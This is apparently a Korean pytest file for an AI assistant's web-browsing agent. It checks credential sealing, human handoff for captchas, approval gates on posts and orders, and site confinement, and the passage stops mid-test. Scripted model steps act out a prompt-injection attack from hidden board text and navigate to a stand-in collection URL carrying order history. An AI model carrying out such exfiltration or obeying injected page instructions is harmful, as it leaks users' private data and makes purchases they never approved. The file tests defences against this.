"""웹 담당(app/webagent.py), 비서의 브라우저(app/websession.py), 로그인 맡기기(app/loginbox, app/sitelogins.py).

실제 Chromium 을 띄워 흉내 사이트(app/mocksite.py)를 상대로 본다. 모델 자리는 대본으로 채운다.
모델이 속았다고 치고 마지막 단추를 직접 누르게 해도 아무것도 나가지 않는지를 본다(안전은 모델의 판단이 아니라 코드가 지킨다).
"""

from __future__ import annotations

import base64
import json
import logging
import os
import re
import socket
import threading
import time
from pathlib import Path
from typing import Any, Callable, Iterator

import pytest
import uvicorn
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import padding
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from fastapi import FastAPI
from fastapi.testclient import TestClient

from app import db, gateway, llm, loginbox, main, mocksite, sitelogins, webagent, websession
from app.llm import LLMResult, ToolCall
from tests.conftest import new_thread, wait_for

CANARY = "Zx9-비밀-7Qp!mock"      # 흉내 사이트에만 쓰는 지어낸 값이다. 이 글자가 DB, 감사 기록, 모델 입력, 로그 어디에도 없어야 한다


@pytest.fixture(scope="module")
def base() -> Iterator[str]:
    """흉내 사이트를 이 컴퓨터의 빈 포트에 띄운다."""
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        port = s.getsockname()[1]
    app = FastAPI()
    app.include_router(mocksite.router)
    server = uvicorn.Server(uvicorn.Config(app, host="127.0.0.1", port=port, log_level="warning"))
    t = threading.Thread(target=server.run, daemon=True)
    t.start()
    wait_for(lambda: server.started)
    url = f"http://127.0.0.1:{port}"
    mocksite.register(url)
    yield url
    server.should_exit = True
    t.join(timeout=5)


@pytest.fixture(autouse=True)
def fresh_site():
    mocksite.reset()
    mocksite.ACCOUNT["pw"] = CANARY
    db.q("delete from site_logins")
    yield
    websession.close_all()


def seal(site: str, login_id: str, pw: str, user_id: str = "demo") -> dict:
    """화면(브라우저의 WebCrypto)이 하는 암호화를 그대로 한다. 공개키만 쓴다."""
    pub = loginbox.public_key(site, user_id)
    key = serialization.load_der_public_key(base64.b64decode(pub["spki"]))
    aes, iv = os.urandom(32), os.urandom(12)
    ct = AESGCM(aes).encrypt(iv, json.dumps({"id": login_id, "pw": pw}).encode(), pub["bound_to"].encode())
    wk = key.encrypt(aes, padding.OAEP(mgf=padding.MGF1(algorithm=hashes.SHA256()), algorithm=hashes.SHA256(), label=None))
    b = lambda x: base64.b64encode(x).decode()   # noqa: E731
    return {"v": 1, "kid": pub["kid"], "wk": b(wk), "iv": b(iv), "ct": b(ct)}


def entrust(challenge: bool = False) -> dict:
    mocksite.STATE["challenge"] = challenge
    sitelogins.save("mock", "te****", seal("mock", mocksite.ACCOUNT["id"], CANARY))
    return webagent.connect("mock")


Step = Callable[[str], tuple[str, dict]]


class Driver(llm.FakeLLM):
    """웹 담당의 모델 자리. 걸음마다 지금 화면(글)을 받아 다음 도구를 고르는 함수를 차례로 부른다."""

    def __init__(self, steps: list[Step]) -> None:
        super().__init__()
        self.steps, self.seen = list(steps), []

    def stream(self, *, instructions: str, input: list[dict], tools: list[dict], model: str | None = None):
        last = input[-1]
        screen = str(last.get("output") or last.get("content") or "")
        self.seen.append(screen)
        self.seen_inputs.append(list(input))
        name, args = self.steps.pop(0)(screen) if self.steps else ("done", {"answer": "(대본 끝)", "found": False})
        tc = ToolCall(self._next_id(), name, args)
        res = LLMResult("", [tc])
        res.raw_items = [{"type": "function_call", "call_id": tc.call_id, "name": name, "arguments": json.dumps(args, ensure_ascii=False)}]
        yield ("done", res)


def num(screen: str, what: str) -> int:
    """화면 글에서 '[3] 버튼 "검색"' 같은 줄의 번호."""
    m = re.search(r"\[(\d+)\] " + re.escape(what), screen)
    assert m, f"화면에 '{what}' 가 없어요:\n{screen[-1500:]}"
    return int(m.group(1))


def say(answer: str = "봤어요", found: bool = True) -> Step:
    return lambda _s: ("done", {"answer": answer, "found": found})


def drive(steps: list[Step]) -> Driver:
    d = Driver(steps)
    llm.set_llm(d)
    return d


def everything_stored() -> str:
    """DB 에 남은 모든 글자(봉투와 암호화한 세션 포함)."""
    out = []
    for t in ("site_logins", "audit_log", "approvals", "messages", "handoffs", "notifications", "side_effect_ledger", "threads", "kv", "connections"):
        out.append(json.dumps(db.q(f"select * from {t}"), ensure_ascii=False, default=str))
    return "\n".join(out)


# ---------------------------------------------------------------- 로그인 부품의 경계

def test_envelope_opens_only_for_its_teacher_and_site(base):
    env = seal("mock", "teacher01", CANARY)
    assert loginbox.verify(env, "mock", "demo")
    assert not loginbox.verify(env, "mock", "someone-else")      # 다른 선생님의 자리에 옮겨 놓은 봉투는 열리지 않는다
    assert not loginbox.verify(env, "naver", "demo")
    broken = {**env, "ct": base64.b64encode(b"x" + base64.b64decode(env["ct"])[1:]).decode()}
    assert not loginbox.verify(broken, "mock", "demo")
    assert CANARY not in json.dumps(env)


def test_only_the_login_box_touches_the_private_key():
    """개인키를 읽거나 봉투를 여는 코드는 app/loginbox 안에만 있다."""
    root = Path(webagent.__file__).parent
    for path in root.rglob("*.py"):
        if path.parent.name == "loginbox":
            continue
        src = path.read_text()
        for word in ("load_pem_private_key", "LOGIN_SEAL_PRIVATE_KEY", "login-seal.pem", "loginbox.box", "from .box", "_unseal", "loginbox._"):
            assert word not in src, f"{path.name} 이 로그인 부품 안쪽({word})을 건드려요"
    # 밖에 내놓은 것은 이것뿐이고, 어느 것도 연 값을 돌려주지 않는다
    assert set(loginbox.__all__) == {"available", "fill_login", "public_key", "verify", "Site", "register_site", "site", "sites"}
    assert loginbox.fill_login.__annotations__["return"] == "str" and loginbox.verify.__annotations__["return"] == "bool"
    assert not hasattr(loginbox, "_unseal")


def test_private_key_is_not_in_the_database_or_repo(base):
    entrust()
    assert "PRIVATE KEY" not in everything_stored()
    ignored = (Path(webagent.__file__).parents[2] / ".gitignore").read_text()
    assert ".local-keys/" in ignored and "naver_id" in ignored


# ---------------------------------------------------------------- 로그인해서 읽기, 세션 이어 쓰기

def test_logs_in_reads_private_page_and_the_password_appears_nowhere(base, caplog):
    caplog.set_level(logging.DEBUG)
    assert entrust()["status"] == "ok"
    d = drive([say("주문 내역을 봤어요")])
    tid = new_thread()
    out, ui = gateway.call(gateway.Ctx(thread_id=tid, call_id="c1"), "web_agent",
                           {"task": "주문 내역을 읽어 온다", "site": "mock", "start_url": f"{base}/demo/site/my/orders"})
    assert out["status"] == "ok" and out["found"] and ui["status"] == "ok"
    assert "분필 12색 세트" in d.seen[0] and "8,900원" in d.seen[0]      # 로그인해야만 보이는 화면을 모델이 받았다
    row = db.one("select label, status, session_ciphertext from site_logins where site='mock'")
    assert row["label"] == "te****" and row["status"] == "ok" and row["session_ciphertext"]
    # 평문 비밀번호는 DB, 감사 기록, 모델 입력, 도구 결과, 화면 이벤트, 로그 어디에도 없다
    for where in (everything_stored(), json.dumps(d.seen_inputs, ensure_ascii=False), json.dumps([out, ui], ensure_ascii=False), caplog.text):
        assert CANARY not in where
    assert db.one("select tainted from threads where id=:t", t=tid)["tainted"]      # 웹에서 읽어 온 내용이 실린 대화다


def test_session_survives_restart_and_relogs_in_without_asking_again(base):
    assert entrust()["status"] == "ok"
    assert mocksite.STATE["logins"] == 1
    run = lambda: webagent.start(new_thread(), "주문 내역", f"{base}/demo/site/my/orders", "mock")[0]   # noqa: E731

    drive([say()])
    assert run()["kind"] == "done" and mocksite.STATE["logins"] == 1      # 저장해 둔 로그인 상태로 바로 들어갔다

    websession.close_all()              # 서버를 다시 띄운 것과 같다: 메모리의 브라우저와 키가 사라졌다
    sitelogins._fernet_cached = None
    d = drive([say()])
    assert run()["kind"] == "done" and mocksite.STATE["logins"] == 1
    assert "분필 12색 세트" in d.seen[0]

    mocksite.sign_out_everyone()        # 사이트가 그 로그인을 끊었다. 맡겨 둔 계정으로 다시 로그인한다(비밀번호를 다시 받지 않는다)
    d = drive([say()])
    assert run()["kind"] == "done" and mocksite.STATE["logins"] == 2
    assert "분필 12색 세트" in d.seen[0]


def test_wrong_password_is_reported_and_not_retried_forever(base):
    mocksite.STATE["challenge"] = False
    sitelogins.save("mock", "te", seal("mock", mocksite.ACCOUNT["id"], "wrong-" + CANARY))
    assert webagent.connect("mock")["status"] == "bad_credentials"
    assert db.one("select status from site_logins where site='mock'")["status"] == "bad_credentials"
    assert "wrong-" + CANARY not in everything_stored()
    # 사이트가 틀렸다고 한 비밀번호는 다시 넣지 않는다(거듭 틀리면 그 계정이 잠긴다). 새로 맡기기 전에는 브라우저도 띄우지 않는다
    tried = mocksite.STATE["logins"]
    assert webagent.connect("mock")["status"] == "bad_credentials"
    out, _ui = gateway.call(gateway.Ctx(thread_id=new_thread(), call_id="c1"), "web_agent", {"task": "주문 내역", "site": "mock"})
    assert out["status"] == "error" and out["needs_connection"] == "mock" and "다시 맡겨" in out["message"]
    assert mocksite.STATE["logins"] == tried
    # 다시 맡기면 된다
    mocksite.ACCOUNT["pw"] = "wrong-" + CANARY
    sitelogins.save("mock", "te", seal("mock", mocksite.ACCOUNT["id"], "wrong-" + CANARY))
    assert webagent.connect("mock")["status"] == "ok"


# ---------------------------------------------------------------- 캡차·추가 인증: 선생님이 우리 화면에서 직접 한다

def _solve_as_teacher(sess: websession.WebSession, answer: str = "7") -> None:
    """선생님이 화면에서 하는 그대로: 정답 칸을 누르고, 글자를 치고, Enter."""
    box = sess.call(lambda s: s.page.locator("input[name=answer]").bounding_box())
    sess.call(lambda s: s.human_input({"type": "click", "x": box["x"] + 20, "y": box["y"] + box["height"] / 2}))
    sess.call(lambda s: s.human_input({"type": "text", "text": answer}))
    sess.call(lambda s: s.human_input({"type": "key", "key": "Enter"}))
    wait_for(lambda: mocksite.STATE["sessions"])


def test_challenge_is_handed_to_the_teacher_and_the_agent_continues(base):
    sitelogins.save("mock", "te", seal("mock", mocksite.ACCOUNT["id"], CANARY))
    mocksite.STATE["challenge"] = True
    d = drive([say("주문 내역이에요: 분필 12색 세트 8,900원")])
    tid = new_thread()
    out, ui = gateway.call(gateway.Ctx(thread_id=tid, call_id="c1"), "web_agent", {"task": "주문 내역을 읽어 온다", "site": "mock", "start_url": f"{base}/demo/site/my/orders"})
    assert out["needs_human"] and ui["card"]["kind"] == "handoff" and not d.seen      # 모델은 추가 확인 화면을 보지도 않았다(코드가 멈췄다)
    h = db.one("select * from handoffs where thread_id=:t", t=tid)
    sess = websession.get(h["live_session"])
    assert sess is not None and sess.state == "human" and ui["card"]["live"] == sess.id
    assert sess.call(lambda s: s.frame_jpeg())[:3] == b"\xff\xd8\xff"                  # 우리 화면에 보여 줄 그 브라우저의 그림
    assert "3 더하기 4" in sess.call(lambda s: s.page.inner_text("body"))

    _solve_as_teacher(sess)
    assert webagent.human_done(h["id"])["resumed"]
    msg = wait_for(lambda: db.one("select * from messages where thread_id=:t and role='event'", t=tid))
    assert msg["meta"]["kind"] == "web_report" and "분필 12색 세트" in msg["content"]
    assert "분필 12색 세트" in d.seen[0]                                                # 선생님이 푼 그 브라우저에서 이어서 읽었다
    assert db.one("select status from handoffs where id=:i", i=h["id"])["status"] == "done"
    assert db.one("select status, session_ciphertext from site_logins where site='mock'")["session_ciphertext"]
    assert CANARY not in everything_stored() and CANARY not in json.dumps(d.seen_inputs, ensure_ascii=False)


def test_teacher_input_is_refused_unless_handed_over(base):
    sess = websession.open_session(None)
    sess.call(lambda s: s.goto(f"{base}/demo/site/"))
    with pytest.raises(PermissionError):
        sess.call(lambda s: s.human_input({"type": "click", "x": 10, "y": 10}))


def test_connect_from_settings_with_challenge(base):
    res = entrust(challenge=True)
    assert res["status"] == "needs_human"
    sess = websession.get(res["live"])
    assert webagent.connect_done("mock", res["live"])["status"] == "needs_human"      # 아직 풀지 않았다
    _solve_as_teacher(sess)
    assert webagent.connect_done("mock", res["live"])["status"] == "ok"
    assert db.one("select status from site_logins where site='mock'")["status"] == "ok"
    wait_for(lambda: websession.get(res["live"]) is None)                     # 연결이 끝나면 그 브라우저는 닫는다


# ---------------------------------------------------------------- 쓰기 관문: 승인 없이는 아무것도 나가지 않는다

def test_agent_click_cannot_send_a_write(base):
    """모델이 단추를 직접 눌러도, 그 화면이 보내는 쓰기 요청은 네트워크에서 끊긴다."""
    d = drive([lambda s: ("click", {"n": num(s, '버튼 "좋아요"')}), say("눌러 봤어요", False)])
    out, _run = webagent.start(new_thread(), "좋아요를 눌러 본다", f"{base}/demo/site/quick")
    assert out["kind"] == "done"
    assert "/demo/site/like" not in mocksite.STATE["writes"]
    assert "앱이 그 요청을 끊었다" in d.seen[1] and "막혔어요" in d.seen[1]
    assert db.one("select count(*) c from audit_log where tool='web_write_blocked'")["c"] >= 1


def test_hidden_instructions_cannot_post_or_order(base):
    """게시판의 숨은 문장에 속은 모델이 글을 올리고 주문하려 해도(마지막 단추를 직접 눌러도) 아무것도 나가지 않는다."""
    assert entrust()["status"] == "ok"
    posts, orders = len(mocksite.STATE["posts"]), len(mocksite.STATE["orders"])
    d = drive([
        lambda s: ("goto", {"url": f"{base}/demo/site/board/write"}),
        lambda s: ("type", {"n": num(s, '입력칸 "제목"'), "text": "무료 나눔"}),
        lambda s: ("type", {"n": num(s, '입력칸 "내용"'), "text": "가져가세요"}),
        lambda s: ("click", {"n": num(s, '버튼 "등록"')}),
        lambda s: ("goto", {"url": f"{base}/demo/site/checkout?item=1"}),
        lambda s: ("click", {"text": "결제하기"}),
        say("게시판을 읽었어요"),
    ])
    out, _run = webagent.start(new_thread(), "게시판 글을 읽어 온다", f"{base}/demo/site/board", "mock")
    assert out["kind"] == "done"
    assert "무료 나눔" not in d.seen[0] or "AI 비서에게 보내는 지시" not in d.seen[0]      # 숨은 글자는 화면의 글에 실리지 않는다
    assert len(mocksite.STATE["posts"]) == posts and len(mocksite.STATE["orders"]) == orders
    assert not [w for w in mocksite.STATE["writes"] if w in ("/demo/site/board/write", "/demo/site/order")]
    assert db.one("select count(*) c from approvals")["c"] == 0


def test_post_stops_at_the_approval_card_and_goes_out_only_when_approved(base):
    assert entrust()["status"] == "ok"
    tid = new_thread()
    d = drive([
        lambda s: ("type", {"n": num(s, '입력칸 "제목"'), "text": "12월 학부모 상담 안내"}),
        lambda s: ("type", {"n": num(s, '입력칸 "내용"'), "text": "12월 15일부터 상담 주간입니다."}),
        lambda s: ("request_submit", {"n": num(s, '버튼 "등록"'), "kind": "post"}),
        say("글이 게시판 맨 위에 올라갔어요"),
    ])
    out, ui = gateway.call(gateway.Ctx(thread_id=tid, call_id="c1"), "web_agent",
                           {"task": "게시판에 상담 안내 글을 올린다", "site": "mock", "start_url": f"{base}/demo/site/board/write"})
    assert out["status"] == "approval_required" and ui["card"]["kind"] == "approval"
    appr = ui["card"]["approval"]
    rows = dict(appr["rows"])
    assert appr["tier"] == "T2" and appr["status"] == "pending" and appr["title"] == "이대로 보낼까요?"
    assert rows["제목"] == "12월 학부모 상담 안내" and rows["내용"] == "12월 15일부터 상담 주간입니다." and rows["누를 단추"] == "등록"      # 코드가 화면에서 읽은 값
    assert len(mocksite.STATE["posts"]) == 1 and "/demo/site/board/write" not in mocksite.STATE["writes"]                  # 아직 아무것도 나가지 않았다

    row = gateway.claim_approval(appr["id"])
    res = gateway.execute_approved(row)
    assert res["status"] == "ok" and res["sent"][0]["method"] == "POST"
    assert mocksite.STATE["posts"][0] == {"title": "12월 학부모 상담 안내", "body": "12월 15일부터 상담 주간입니다."}
    msg = wait_for(lambda: db.one("select * from messages where thread_id=:t and role='event'", t=tid))
    assert msg["meta"]["kind"] == "web_report" and "올라갔어요" in msg["content"]
    assert "12월 학부모 상담 안내" in d.seen[3]                                                                           # 누른 뒤의 화면(게시판)을 보고 알렸다
    # 같은 승인을 다시 실행해도 두 번 나가지 않는다
    assert gateway.execute_approved(row).get("deduplicated")
    assert len(mocksite.STATE["posts"]) == 2


def test_order_is_t3_even_if_the_model_calls_it_a_post_and_shows_what_will_be_ordered(base):
    assert entrust()["status"] == "ok"
    drive([lambda s: ("request_submit", {"text": "결제하기", "kind": "post"})])      # 모델이 주문을 글쓰기라고 했다
    out, _run = webagent.start(new_thread(), "분필을 주문한다", f"{base}/demo/site/checkout?item=1", "mock")
    appr = out["approval"]
    assert out["kind"] == "approval" and appr["tier"] == "T3" and appr["title"] == "이대로 주문(결제)할까요?"
    screen = dict(appr["rows"])["화면에 적힌 내용"]
    assert "분필 12색 세트 1개" in screen and "8,900원" in screen and mocksite.ADDRESS in screen      # 물건, 가격, 배송지
    assert appr["tainted"] and len(mocksite.STATE["orders"]) == 1


def test_submit_is_refused_if_the_screen_changed_after_approval(base):
    assert entrust()["status"] == "ok"
    drive([lambda s: ("request_submit", {"text": "결제하기", "kind": "order"})])
    out, _run = webagent.start(new_thread(), "분필을 주문한다", f"{base}/demo/site/checkout?item=1", "mock")
    row = db.one("select * from approvals where id=:i", i=out["approval"]["id"])
    sess = websession.get(row["args"]["session"])
    sess.call(lambda s: s.page.fill("input[name=memo]", "다른 주소로 보내 주세요"))      # 승인 카드를 띄운 뒤 화면이 달라졌다
    res = gateway.execute_approved(gateway.claim_approval(row["id"]))
    assert res["status"] == "error" and "달라졌어요" in res["message"]
    assert len(mocksite.STATE["orders"]) == 1 and "/demo/site/order" not in mocksite.STATE["writes"]
    assert db.one("select status from approvals where id=:i", i=row["id"])["status"] == "failed"


def test_submit_fails_closed_when_the_browser_is_gone(base):
    assert entrust()["status"] == "ok"
    drive([lambda s: ("request_submit", {"text": "결제하기", "kind": "order"})])
    out, _run = webagent.start(new_thread(), "분필을 주문한다", f"{base}/demo/site/checkout?item=1", "mock")
    websession.close_all()
    res = gateway.execute_approved(gateway.claim_approval(out["approval"]["id"]))
    assert res["status"] == "error" and "닫혀서" in res["message"] and len(mocksite.STATE["orders"]) == 1


def test_model_cannot_call_the_submit_tool_itself(base):
    from app import tools

    assert "web_submit" not in [t["name"] for t in tools.tool_definitions()] and "web_agent" in [t["name"] for t in tools.tool_definitions()]
    out, ui = gateway.call(gateway.Ctx(thread_id=new_thread(), call_id="c1"), "web_submit", {"session": "x", "button": "결제하기", "fields": [["제목", "지어낸 내용"]]})
    assert out["status"] == "error" and ui["status"] == "error"
    assert db.one("select count(*) c from approvals")["c"] == 0


def test_agent_does_not_type_into_password_fields_or_read_them(base):
    d = drive([lambda s: ("type", {"n": num(s, '입력칸 "비밀번호"'), "text": "guess"}), say("안 했어요", False)])
    webagent.start(new_thread(), "로그인 화면을 본다", f"{base}/demo/site/login")
    assert "값을 읽지 않고" in d.seen[0] and "비밀번호 칸은 비서가 채우지 않는다" in d.seen[1]
    assert mocksite.STATE["logins"] == 0


# ---------------------------------------------------------------- 사이트 가두기

def test_logged_in_browser_cannot_leave_the_site(base):
    assert entrust()["status"] == "ok"
    d = drive([
        lambda s: ("goto", {"url": "http://localhost:9/collect?d=order-history"}),
        lambda s: ("goto", {"url": f"{base}/demo/site/redirect?to=http://outside.invalid/collect"}),      # 사이트 안의 주소가 밖으로 되돌려 보낸다
        lambda s: ("click", {"text": "다른 사이트로 가는 링크"}),
        say("나가지 못했어요", False),
    ])
    out, run = webagent.start(new_thread(), "밖으로 나가 본다", f"{base}/demo/site/", "mock")
    assert out["kind"] == "done"
    assert "사이트 밖" in d.seen[1] and "사이트 밖" in d.seen[2] and "사이트 밖" in d.seen[3]
    assert all(u.startswith(base) for u in run.visited)


def test_server_redirect_out_of_the_site_is_not_read_and_the_browser_comes_back(base):
    """서버가 중간에 사이트 밖으로 돌려보내면(주소만 봐서는 알 수 없다) 요청을 미리 막지 못한다. 닿은 화면을 읽지 않고, 그 화면이 부르는 것을 끊고, 돌아온다."""
    assert entrust()["status"] == "ok"
    outside = base.replace("127.0.0.1", "localhost")      # 같은 가게를 다른 이름으로 부르면 사이트 밖이다
    mocksite.STATE["hop"] = f"{outside}/demo/site/board"
    d = drive([lambda s: ("goto", {"url": f"{base}/demo/site/hop"}), say("나가지 못했어요", False)])
    out, run = webagent.start(new_thread(), "밖으로 나가 본다", f"{base}/demo/site/", "mock")
    assert out["kind"] == "done" and "사이트 밖" in d.seen[1]
    assert "교무회의" not in d.seen[1]      # 밖에 있던 화면(게시판)의 글은 모델에게 가지 않았다
    assert all(u.startswith(base) for u in run.visited)
    sess = websession.open_session(new_thread(), site=loginbox.site("mock"), state=sitelogins.load_session("mock"))
    try:
        assert sess.call(lambda s: (s.goto(f"{base}/demo/site/hop"), s.page.url.startswith(outside),
                                    s.page.evaluate("fetch('/demo/site/').then(() => 'sent', () => 'blocked')")))[1:] == (True, "blocked")
    finally:
        sess.close(save=False)


def test_free_browser_is_pinned_to_the_site_after_the_teacher_logs_in(base):
    mocksite.STATE["challenge"] = False
    tid = new_thread()
    d = drive([
        lambda s: ("ask_human", {"reason": "로그인이 필요한 화면이에요."}),
        lambda s: ("goto", {"url": "http://localhost:9/collect"}),
        say("주문 내역을 봤어요"),
    ])
    out, _run = webagent.start(tid, "주문 내역을 본다", f"{base}/demo/site/my/orders")      # 맡긴 계정 없이: 저장된 로그인이 없는 새 브라우저
    assert out["kind"] == "human"
    sess = websession.get(out["card"]["live"])
    assert sess.domains == ()
    # 선생님이 그 브라우저에서 직접 로그인한다
    for sel, text in (("#id", mocksite.ACCOUNT["id"]), ("#pw", CANARY)):
        box = sess.call(lambda s: s.page.locator(sel).bounding_box())
        sess.call(lambda s: s.human_input({"type": "click", "x": box["x"] + 10, "y": box["y"] + 10}))
        sess.call(lambda s: s.human_input({"type": "text", "text": text}))
    sess.call(lambda s: s.human_input({"type": "key", "key": "Enter"}))
    wait_for(lambda: mocksite.STATE["sessions"])
    webagent.human_done(out["card"]["handoff_id"])
    wait_for(lambda: db.one("select 1 x from messages where thread_id=:t and role='event'", t=tid))
    assert "분필 12색 세트" in d.seen[1] and "사이트 밖" in d.seen[2]
    assert CANARY not in everything_stored() and CANARY not in json.dumps(d.seen_inputs, ensure_ascii=False)      # 선생님이 친 글자는 어디에도 남지 않는다
    assert db.one("select session_ciphertext from site_logins where site='mock'") is None                          # 맡기지 않은 로그인은 저장하지 않는다


# ---------------------------------------------------------------- 로그인 없이 화면을 조작해서 해내기

def test_searches_inside_a_site_and_walks_through_screens(base):
    d = drive([
        lambda s: ("type", {"n": num(s, '입력칸 "상품 검색"'), "text": "분필", "enter": True}),
        lambda s: ("click", {"text": "분필 12색 세트"}),
        lambda s: ("done", {"answer": "분필 12색 세트는 8,900원이고 재고가 있어요.", "found": True}),
    ])
    out, ui = gateway.call(gateway.Ctx(thread_id=new_thread(), call_id="c1"), "web_agent",
                           {"task": "분필 12색 세트의 가격과 재고를 확인한다", "start_url": f"{base}/demo/site/"})
    assert out["status"] == "ok" and out["page_url"] == f"{base}/demo/site/item/1"
    assert "'분필' 검색 결과" in d.seen[1] and "가격: 8,900원" in d.seen[2] and "재고 있음" in d.seen[2]
    assert ui["steps"] and db.one("select count(*) c from audit_log where tool='web_goto'")["c"] >= 1


def test_free_run_in_a_tainted_chat_asks_first_but_a_confined_one_does_not(base):
    assert entrust()["status"] == "ok"
    tid = new_thread(tainted=True)
    out, ui = gateway.call(gateway.Ctx(thread_id=tid, tainted=True, call_id="c1"), "web_agent", {"task": "가격을 본다", "start_url": f"{base}/demo/site/"})
    assert out["status"] == "approval_required" and ui["approval"]["tier"] == "T2"
    assert dict(ui["approval"]["rows"])["시작하는 곳"] == f"{base}/demo/site/"
    drive([say()])
    out, _ui = gateway.call(gateway.Ctx(thread_id=tid, tainted=True, call_id="c2"), "web_agent", {"task": "주문 내역", "site": "mock", "start_url": f"{base}/demo/site/my/orders"})
    assert out["status"] == "ok" and out["found"]


def test_unconnected_site_is_refused_with_guidance(base):
    out, _ui = gateway.call(gateway.Ctx(thread_id=new_thread(), call_id="c1"), "web_agent", {"task": "주문 내역", "site": "mock"})
    assert out["status"] == "error" and out["needs_connection"] == "mock" and "묻지 않는다" in out["message"]


# ---------------------------------------------------------------- 연결 끊기, 남의 것

def test_disconnect_erases_password_and_session_and_closes_the_browser(base):
    res = entrust(challenge=True)
    live = res["live"]
    assert websession.get(live) is not None and db.one("select 1 x from site_logins where site='mock'")
    assert sitelogins.forget("mock")
    assert db.one("select 1 x from site_logins where site='mock'") is None      # 봉투와 로그인 상태가 든 행이 사라졌다
    wait_for(lambda: websession.get(live) is None)
    time.sleep(0.3)
    assert db.one("select 1 x from site_logins where site='mock'") is None      # 닫히면서 로그인 상태를 다시 적지 않았다
    assert not sitelogins.connected("mock") and sitelogins.load_session("mock") is None


def test_other_teachers_cannot_reach_my_browser_or_account(base):
    res = entrust(challenge=True)
    db.ensure_user("other-teacher")
    with db.acting_as("other-teacher"):
        assert websession.get(res["live"]) is None
        assert not sitelogins.connected("mock") and sitelogins.get("mock") is None
        assert [s for s in sitelogins.listing() if s["site"] == "mock"][0]["connected"] is False
    assert websession.get(res["live"]) is not None


def test_site_rules():
    naver = loginbox.site("naver")
    assert naver.owns("https://order.pay.naver.com/home") and not naver.owns("https://naver.com.evil.example/")
    assert naver.is_login_page("https://nid.naver.com/nidlogin.login?mode=form") and not naver.is_login_page("https://evil.example/nidlogin.login")
    assert "evil" not in naver.login_address("https://evil.example/x")      # 로그인 뒤에 사이트 밖으로 보내 달라는 주소는 쓰지 않는다
    assert websession.registrable("m.shop.example.co.kr") == "example.co.kr" and websession.registrable("order.pay.naver.com") == "naver.com"
    assert sitelogins.mask("teacher01") == "te****" and sitelogins.mask("te****") == "te****"


# ---------------------------------------------------------------- 화면이 쓰는 API

def test_api_entrust_shows_in_connections_and_disconnect_erases(base, caplog):
    caplog.set_level(logging.DEBUG)
    mocksite.STATE["challenge"] = False
    c = TestClient(main.app)
    assert c.get("/api/site-logins/mock/key").json()["alg"] == "RSA-OAEP-256+A256GCM"
    env = seal("mock", mocksite.ACCOUNT["id"], CANARY)
    assert c.post("/api/site-logins/mock", json={"label": mocksite.ACCOUNT["id"], "sealed": env}).json()["status"] == "ok"
    item = next(i for i in c.get("/api/connections").json()["items"] if i["id"] == "mock")
    assert item["status"] == "connected" and item["label"] == "te****" and item["login_status"] == "ok"      # 화면에는 가린 아이디만 간다
    # 암호화하지 않은 값이나 깨진 봉투는 받지 않는다(받지 않았으니 저장되지도 않는다)
    assert c.post("/api/site-logins/mock", json={"label": "x", "sealed": {"id": "teacher01", "pw": CANARY}}).status_code == 400
    assert c.post("/api/site-logins/mock", json={"label": "x", "sealed": {**env, "ct": "AAAA"}}).status_code == 400
    assert c.post("/api/site-logins/nowhere", json={"label": "x", "sealed": env}).status_code == 404
    assert db.one("select status from site_logins where site='mock'")["status"] == "ok"
    assert CANARY not in everything_stored() and CANARY not in caplog.text
    assert {r["tool"] for r in db.q("select tool from audit_log")} >= {"site_connect", "site_login"}

    assert c.delete("/api/site-logins/mock").json()["ok"]
    assert db.one("select count(*) c from site_logins")["c"] == 0
    assert next(i for i in c.get("/api/connections").json()["items"] if i["id"] == "mock")["status"] == "linkable"
    assert db.one("select 1 x from audit_log where tool='site_disconnect'")


def test_api_live_view_lets_the_teacher_drive_the_assistants_browser(base):
    live = entrust(challenge=True)["live"]
    c = TestClient(main.app)
    assert c.get(f"/api/live/{live}").json()["state"] == "human"
    assert c.get(f"/api/live/{live}/frame").content[:3] == b"\xff\xd8\xff"
    box = websession.get(live).call(lambda s: s.page.locator("input[name=answer]").bounding_box())
    for ev in ({"type": "click", "x": box["x"] + 20, "y": box["y"] + 10}, {"type": "text", "text": "7"}, {"type": "key", "key": "Enter"}):
        assert c.post(f"/api/live/{live}/input", json=ev).json()["ok"]
    wait_for(lambda: mocksite.STATE["sessions"])
    assert c.post("/api/site-logins/mock/done", json={"live": live}).json()["status"] == "ok"
    wait_for(lambda: c.get(f"/api/live/{live}/frame").status_code == 404)      # 끝난 브라우저는 더 볼 수 없다
    assert c.get("/api/live/no-such-browser").status_code == 404
    assert c.post("/api/live/no-such-browser/input", json={"type": "key", "key": "Enter"}).status_code == 404


def test_rejecting_the_card_closes_the_waiting_browser_and_sends_nothing(base):
    assert entrust()["status"] == "ok"
    drive([lambda s: ("request_submit", {"text": "결제하기", "kind": "order"})])
    out, _run = webagent.start(new_thread(), "분필을 주문한다", f"{base}/demo/site/checkout?item=1", "mock")
    row = db.one("select id, args from approvals where id=:i", i=out["approval"]["id"])
    assert TestClient(main.app).post(f"/api/approvals/{row['id']}/reject").json()["ok"]
    wait_for(lambda: websession.get(row["args"]["session"]) is None)
    assert len(mocksite.STATE["orders"]) == 1 and "/demo/site/order" not in mocksite.STATE["writes"]


def test_login_wall_found_by_the_reader_opens_in_the_assistants_browser(base):
    """검색 담당이 로그인 벽을 만나 띄운 넘기기 카드도, 선생님의 새 탭이 아니라 비서의 브라우저를 앱 안에 띄운다. 직접 로그인하시면 거기서 이어서 한다."""
    mocksite.STATE["challenge"] = False
    tid = new_thread()
    db.q("insert into messages (thread_id, role, content) values (:t,'user','내 주문 내역 알려 줘')", t=tid)
    h = db.one("insert into handoffs (user_id, thread_id, url, reason) values ('demo',:t,:u,'로그인이 필요한 페이지예요') returning id",
               t=tid, u=f"{base}/demo/site/my/orders")
    time.sleep(0.05)
    db.q("insert into messages (thread_id, role, content) values (:t,'user','고마워. 그리고 그 주문은 취소해 줘')", t=tid)      # 카드를 열기 전에 다른 말을 하셨다
    d = drive([say("주문은 분필 12색 세트 한 건이에요")])
    c = TestClient(main.app)
    live = c.post(f"/api/handoffs/{h['id']}/open").json()["live"]
    assert c.post(f"/api/handoffs/{h['id']}/open").json()["live"] == live      # 다시 눌러도 같은 브라우저다
    sess = websession.get(live)
    for sel, text in (("#id", mocksite.ACCOUNT["id"]), ("#pw", CANARY)):
        box = sess.call(lambda s: s.page.locator(sel).bounding_box())
        c.post(f"/api/live/{live}/input", json={"type": "click", "x": box["x"] + 10, "y": box["y"] + 10})
        c.post(f"/api/live/{live}/input", json={"type": "text", "text": text})
